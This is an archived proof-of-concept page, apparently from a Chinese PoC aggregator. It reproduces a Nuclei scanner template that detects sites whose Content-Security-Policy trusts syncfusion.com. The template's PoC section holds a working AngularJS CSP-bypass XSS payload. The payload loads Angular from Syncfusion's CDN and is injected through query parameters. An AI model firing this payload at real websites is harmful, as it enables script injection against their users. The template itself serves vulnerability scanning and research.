---
title: 'syncfusion-cdn-csp-bypass: Content-Security-Policy Bypass - Syncfusion CDN'
cve: ''
severity: 中危
type: ''
vendor: ''
product: syncfusion cdn
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/syncfusion-cdn-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/T2a9YaMgbZRvE1gGmm5fq8-goT5upaUjENnqTEOrtu0N_eC_Sc7OJZFc5kZ1Coa44TpI0OWRUTBxsfJtNwJhTXeS_EKHv2_hFBNM9keX-_I35LRqCI8
references:
- https://ej2.syncfusion.com/javascript/documentation/common/troubleshoot/content-security-policy
- https://ej2.syncfusion.com/angular/documentation/common/troubleshooting/csp-errors
- https://ej2.syncfusion.com/javascript/documentation/common/how-to/csp-errors
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.jsdelivr.com/package/npm/csp-bypass
- https://github.com/CanardMandarin/csp-bypass
- https://www.syncfusion.com/blogs/post/asp-dot-net-mvc-content-security-policy
- https://blazor.syncfusion.com/documentation/common/content-security-policy
- https://ej2.syncfusion.com/react/documentation/troubleshoot/content-security-policy
---

# syncfusion-cdn-csp-bypass: Content-Security-Policy Bypass - Syncfusion CDN

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T2a9YaMgbZRvE1gGmm5fq8-goT5upaUjENnqTEOrtu0N_eC_Sc7OJZFc5kZ1Coa44TpI0OWRUTBxsfJtNwJhTXeS_EKHv2_hFBNM9keX-_I35LRqCI8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：syncfusion cdn
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: syncfusion-cdn-csp-bypass

info:
  name: Content-Security-Policy Bypass - Syncfusion CDN
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,syncfusion-cdn,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "syncfusion.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: syncfusion_cdn_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://cdn.syncfusion.com/js/assets/external/angular.min.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "syncfusion_cdn_csp_xss == true"
# digest: 4a0a00473045022100d477678cabc8ddecaea5a7cb76365c3e3705fab519016da4c95edeab64bbeffc022060917e8cf392407ce772a54fbf44028c544d843d971d1933b8e71fa9bee26f2c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_syncfusion-cdn-csp-bypass-content-security-policy-bypass-syncfusion-cdn.yaml`](../../pocs/2025/2025_syncfusion-cdn-csp-bypass-content-security-policy-bypass-syncfusion-cdn.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/syncfusion-cdn-csp-bypass.yaml
- https://ej2.syncfusion.com/javascript/documentation/common/troubleshoot/content-security-policy
- https://ej2.syncfusion.com/angular/documentation/common/troubleshooting/csp-errors
- https://ej2.syncfusion.com/javascript/documentation/common/how-to/csp-errors
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.jsdelivr.com/package/npm/csp-bypass
- https://github.com/CanardMandarin/csp-bypass
- https://www.syncfusion.com/blogs/post/asp-dot-net-mvc-content-security-policy
- https://blazor.syncfusion.com/documentation/common/content-security-policy
- https://ej2.syncfusion.com/react/documentation/troubleshoot/content-security-policy
